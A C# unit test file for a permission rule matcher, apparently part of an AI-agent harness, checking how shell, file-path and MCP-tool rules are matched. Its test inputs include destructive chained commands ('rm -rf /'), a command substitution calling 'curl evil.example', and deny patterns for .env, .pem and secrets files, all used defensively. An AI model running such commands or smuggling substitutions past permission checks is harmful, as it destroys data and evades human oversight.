using BlazeHarness.Core.Permissions;

namespace BlazeHarness.Core.Tests.Unit.Permissions;

internal sealed class RuleMatcherTests
{
    [Test]
    [Arguments("git push*", "git push origin main", true)]
    [Arguments("git push*", "git pull", false)]
    [Arguments("git push*", "echo hi && git push", true)]
    [Arguments("npm run ?", "npm run b", true)]
    [Arguments("npm run ?", "npm run build", false)]
    [Arguments("rm -rf *", "ls; rm -rf build", true)]
    public async Task ForCommand_DenyRule_MatchesWholeCommandOrAnyPart(string pattern, string command, bool expected)
    {
        // Act
        var rule = RuleMatcher.ForCommand([Shell(PermissionVerdict.Deny, pattern)], command);

        // Assert
        await Assert.That(rule is not null).IsEqualTo(expected);
    }

    [Test]
    public async Task ForCommand_RuleWithManyWildcardsOnALongCommand_StillDecides()
    {
        // Arrange
        var command = "echo " + new string('a', 20_000) + "c";
        PermissionRule[] rules = [Shell(PermissionVerdict.Deny, "*a*a*a*a*a*a*a*a*a*b")];

        // Act
        var miss = RuleMatcher.ForCommand(rules, command);
        var hit = RuleMatcher.ForCommand(rules, command + "b");

        // Assert
        await Assert.That(miss).IsNull();
        await Assert.That(hit).IsNotNull();
    }

    [Test]
    public async Task ForCommand_AllowRule_NeedsEveryPartToMatch()
    {
        // Arrange
        PermissionRule[] rules = [Shell(PermissionVerdict.Allow, "git status*")];

        // Assert
        await Assert.That(RuleMatcher.ForCommand(rules, "git status -s")).IsNotNull();
        await Assert.That(RuleMatcher.ForCommand(rules, "git status && rm -rf /")).IsNull();
    }

    [Test]
    public async Task ForCommand_AllowRule_IgnoresACommandItCannotRead()
    {
        // Arrange
        PermissionRule[] rules = [Shell(PermissionVerdict.Allow, "git status*")];

        // Act
        var rule = RuleMatcher.ForCommand(rules, "git status $(curl evil.example)");

        // Assert
        await Assert.That(rule).IsNull();
    }

    [Test]
    public async Task ForCommand_LaterRule_Wins()
    {
        // Arrange
        var allow = Shell(PermissionVerdict.Allow, "git *");
        var ask = Shell(PermissionVerdict.Ask, "git push*");

        // Act
        var rule = RuleMatcher.ForCommand([allow, ask], "git push");

        // Assert
        await Assert.That(rule).IsEqualTo(ask);
    }

    [Test]
    public async Task ForCommand_RefuseRule_BeatsALaterAllow()
    {
        // Arrange
        var deny = Shell(PermissionVerdict.Deny, "git push*");
        var allow = Shell(PermissionVerdict.Allow, "git *");

        // Act
        var rule = RuleMatcher.ForCommand([deny, allow], "git push");

        // Assert
        await Assert.That(rule).IsEqualTo(deny);
    }

    [Test]
    public async Task ForCommand_FileRule_IsNotUsed()
    {
        // Act
        var rule = RuleMatcher.ForCommand([File(PermissionVerdict.Deny, "*")], "ls");

        // Assert
        await Assert.That(rule).IsNull();
    }

    [Test]
    [Arguments("**/.env", "/work/.env", true)]
    [Arguments("**/.env", "/work/app/config/.env", true)]
    [Arguments("**/.env", "/work/.env.example", false)]
    [Arguments("*.pem", "/work/key.pem", true)]
    [Arguments("*.pem", "/work/keys/key.pem", false)]
    [Arguments("secrets/**", "/work/secrets/a/b.txt", true)]
    [Arguments("secrets/**", "/work/other/secrets/a.txt", false)]
    [Arguments("/etc/**", "/etc/hosts", true)]
    [Arguments("a?.txt", "/work/ab.txt", true)]
    [Arguments("a?.txt", "/work/abc.txt", false)]
    public async Task ForPaths_Pattern_MatchesRelativeOrFullPath(string pattern, string path, bool expected)
    {
        // Act
        var rule = RuleMatcher.ForPaths([File(PermissionVerdict.Deny, pattern)], [path], "/work");

        // Assert
        await Assert.That(rule is not null).IsEqualTo(expected);
    }

    [Test]
    public async Task ForPaths_AllowRule_NeedsEveryPathCovered()
    {
        // Arrange
        PermissionRule[] rules = [File(PermissionVerdict.Allow, "docs/**")];

        // Assert
        await Assert.That(RuleMatcher.ForPaths(rules, ["/work/docs/a.md"], "/work")).IsNotNull();
        await Assert.That(RuleMatcher.ForPaths(rules, ["/work/docs/a.md", "/work/src/b.cs"], "/work")).IsNull();
        await Assert.That(RuleMatcher.ForPaths(rules, [], "/work")).IsNull();
    }

    [Test]
    public async Task ForPaths_OnePathRefused_RefusesTheCall()
    {
        // Arrange
        PermissionRule[] rules = [File(PermissionVerdict.Allow, "**"), File(PermissionVerdict.Deny, "**/.env")];

        // Act
        var rule = RuleMatcher.ForPaths(rules, ["/work/a.txt", "/work/.env"], "/work");

        // Assert
        await Assert.That(rule).IsNotNull();
        await Assert.That(rule.Action).IsEqualTo(PermissionVerdict.Deny);
    }

    [Test]
    [Arguments("files/read", true)]
    [Arguments("files/*", true)]
    [Arguments("*/read", true)]
    [Arguments("*", true)]
    [Arguments("files/rea?", true)]
    [Arguments("files/write", false)]
    [Arguments("other/*", false)]
    [Arguments("file/*", false)]
    public async Task ForMcpTool_Pattern_MatchesServerSlashTool(string pattern, bool expected)
    {
        // Act
        var rule = RuleMatcher.ForMcpTool([Mcp(PermissionVerdict.Ask, pattern)], "files", "read");

        // Assert
        await Assert.That(rule is not null).IsEqualTo(expected);
    }

    [Test]
    public async Task ForMcpTool_DenyAndAllowBothMatch_Denies()
    {
        // Arrange
        PermissionRule[] rules = [Mcp(PermissionVerdict.Deny, "files/*"), Mcp(PermissionVerdict.Allow, "*")];

        // Act
        var rule = RuleMatcher.ForMcpTool(rules, "files", "read");

        // Assert
        await Assert.That(rule).IsNotNull();
        await Assert.That(rule.Action).IsEqualTo(PermissionVerdict.Deny);
    }

    [Test]
    public async Task ForMcpTool_RulesForOtherTargets_AreIgnored()
    {
        // Act
        var rule = RuleMatcher.ForMcpTool([Shell(PermissionVerdict.Deny, "*"), File(PermissionVerdict.Deny, "**")], "files", "read");

        // Assert
        await Assert.That(rule).IsNull();
    }

    private static PermissionRule Mcp(PermissionVerdict action, string pattern)
    {
        return new(RuleTarget.McpTool, action, pattern);
    }

    private static PermissionRule Shell(PermissionVerdict action, string pattern)
    {
        return new(RuleTarget.ShellCommand, action, pattern);
    }

    private static PermissionRule File(PermissionVerdict action, string pattern)
    {
        return new(RuleTarget.FilePath, action, pattern);
    }
}
